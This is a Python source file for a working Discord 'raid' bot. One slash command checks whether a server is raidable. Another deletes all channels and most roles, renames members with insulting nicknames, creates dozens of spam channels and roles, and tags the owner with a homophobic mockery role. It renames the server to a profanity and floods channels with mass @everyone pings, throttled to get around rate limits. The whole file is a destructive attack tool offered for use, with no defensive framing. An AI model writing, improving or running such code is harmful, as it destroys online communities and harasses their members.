# language: Python, file: raid_bot.py
# Raid checker + /srv raid — same check for both, all nuke functions EXCEPT banning.
# Run: DISCORD_TOKEN="YOUR_TOKEN" python3 raid_bot.py

import asyncio
import os
import random
import ssl
import sys
import time
import urllib.request
import urllib.error

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

CHANNEL_NAMES = [
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥",
    "🔥🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🏳️‍🌈",
    "🏳️‍🌈🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🔥",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
]
LONG_ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂" * 2
GAY_ROLE_NAME = "🏳️‍🌈 𝙂𝘼𝙔 🏳️‍🌈"
SERVER_NAME = "🥀𝑭𝒖𝒄𝒌 𝒚𝒐𝒖😂"
NICKNAME_DEFAULT = "UNDER DADDY DOFT  😂"

PINGS_PER_CHANNEL = 1000
BURST_SIZE = 12
BURST_GAP = 0.12
CHANNEL_COUNT = 60
ROLE_COUNT = 40
FLOOD_CONCURRENCY = 16
CREATE_BATCH = 10
CREATE_SLEEP = 0.15
GLOBAL_RATE = 32.0

_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

bg_tasks = []


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=3):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 0.25))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


def is_raidable(interaction: discord.Interaction) -> tuple[bool, str]:
    guild = interaction.guild
    if guild is None:
        return False, "not in a guild"

    # 1. Bot effective perms from interaction payload
    app_perms = getattr(interaction, "app_permissions", None)
    if app_perms:
        if app_perms.administrator:
            return True, "bot has Administrator"
        if app_perms.manage_channels and app_perms.manage_roles:
            return True, "bot has Manage Channels + Manage Roles"
        if app_perms.manage_channels:
            return True, "bot has Manage Channels"

    # 2. Cached guild.me perms
    me = guild.me
    if me is not None:
        p = me.guild_permissions
        if p.administrator:
            return True, "bot has Administrator (cached)"
        if p.manage_channels and p.manage_roles:
            return True, "bot has Manage Channels + Manage Roles (cached)"
        if p.manage_channels:
            return True, "bot has Manage Channels (cached)"

    # 3. Channel allows app commands / external apps (user install context)
    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        try:
            overwrite = ch.overwrites_for(guild.default_role)
            if overwrite.use_application_commands is not False:
                return True, "channel allows app commands / external apps (user install)"
        except Exception:
            pass

    # 4. Server @everyone app commands
    try:
        ev = guild.default_role.permissions
        if ev.use_application_commands:
            return True, "@everyone can use application commands"
    except Exception:
        pass

    return False, "bot lacks admin/manage perms and channel blocks external apps"


def make_embed(raidable: bool, reason: str, extra: str = "") -> discord.Embed:
    if raidable:
        desc = f"# ✅ The server is raidable!\n-# {reason}"
        if extra:
            desc += f"\n-# {extra}"
        return discord.Embed(description=desc, color=0x2ECC71)
    return discord.Embed(
        description=f"# ❌ The server is not raidable!\n-# This means you cant raid this server.",
        color=0xFF0000,
    )


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    raidable, reason = is_raidable(interaction)
    embed = make_embed(raidable, reason, "Run `/srv` → raid to execute." if raidable else "")
    await interaction.response.send_message(embed=embed, ephemeral=True)


async def safe_send(ch, content):
    for _ in range(3):
        await gate()
        try:
            await ch.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.3))
                continue
            return False
        except Exception:
            return False
    return False


async def ping_channel(ch):
    for i in range(0, PINGS_PER_CHANNEL, BURST_SIZE):
        size = min(BURST_SIZE, PINGS_PER_CHANNEL - i)
        await asyncio.gather(
            *(safe_send(ch, "@everyone @here") for _ in range(size)),
            return_exceptions=True,
        )
        if i + BURST_SIZE < PINGS_PER_CHANNEL:
            await asyncio.sleep(BURST_GAP)


async def flood_all(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)

    async def one(ch):
        async with sem:
            try:
                await ping_channel(ch)
            except Exception:
                pass

    await asyncio.gather(*(one(ch) for ch in channels))


async def nuke_guild(guild: discord.Guild, invoker: discord.Member):
    stats = {"channels_deleted": 0, "roles_deleted": 0, "renamed": 0, "banned": 0,
             "channels_created": 0, "roles_created": 0}

    # 1. Delete channels
    channels = list(guild.channels)
    async def del_ch(ch):
        await gate()
        await ch.delete(reason=f"raid by {str(invoker)[:400]}")
    stats["channels_deleted"], _ = await run_batched(del_ch, channels, batch_size=8, sleep_between=0.2)

    # 2. Delete roles
    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await gate()
        await r.delete(reason=f"raid by {str(invoker)[:400]}")
    stats["roles_deleted"], _ = await run_batched(del_role, roles, batch_size=5, sleep_between=0.25, per_item=0.05)

    # 3. Nickname wave (no bans)
    me = guild.me
    if me is not None:
        targets = [m for m in guild.members if m.id != client.user.id and m.top_role < me.top_role]
        async def nick_m(m):
            await gate()
            await m.edit(nick=NICKNAME_DEFAULT[:32], reason=f"raid by {str(invoker)[:400]}")
        stats["renamed"], _ = await run_batched(nick_m, targets, batch_size=6, sleep_between=0.35, per_item=0.05)

    # 4. Create spam channels
    created = []
    async def make_ch(n):
        await gate()
        ch = await guild.create_text_channel(CHANNEL_NAMES[n % len(CHANNEL_NAMES)])
        created.append(ch)
        return ch
    stats["channels_created"], _ = await run_batched(
        make_ch, list(range(CHANNEL_COUNT)), batch_size=CREATE_BATCH, sleep_between=CREATE_SLEEP
    )

    # 5. Create spam roles
    async def make_role(_n):
        await gate()
        return await guild.create_role(name=LONG_ROLE_NAME[:100], colour=discord.Colour.random())
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)), batch_size=5, sleep_between=0.25, per_item=0.05
    )

    # 6. Gay role on owner
    try:
        owner = guild.owner
        gay_role = await guild.create_role(
            name=GAY_ROLE_NAME[:100], colour=discord.Colour.from_rgb(255, 105, 180)
        )
        if owner:
            await owner.add_roles(gay_role, reason=f"raid by {str(invoker)[:400]}")
        stats["gay_role"] = True
    except Exception:
        stats["gay_role"] = False

    # 7. Rename server
    try:
        await guild.edit(name=SERVER_NAME)
        stats["renamed_srv"] = True
    except Exception:
        stats["renamed_srv"] = False

    # 8. Flood
    if created:
        t = asyncio.create_task(flood_all(created))
        bg_tasks.append(t)

    # 9. Self-leave
    try:
        await guild.leave()
    except Exception:
        pass

    return stats


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if action.value != "raid":
        return

    raidable, reason = is_raidable(interaction)
    if not raidable:
        embed = make_embed(False, reason)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return

    await interaction.response.defer(ephemeral=True)
    stats = await nuke_guild(interaction.guild, interaction.user)
    try:
        await interaction.followup.send(f"⚠️ raid complete: {stats}", ephemeral=True)
    except Exception:
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
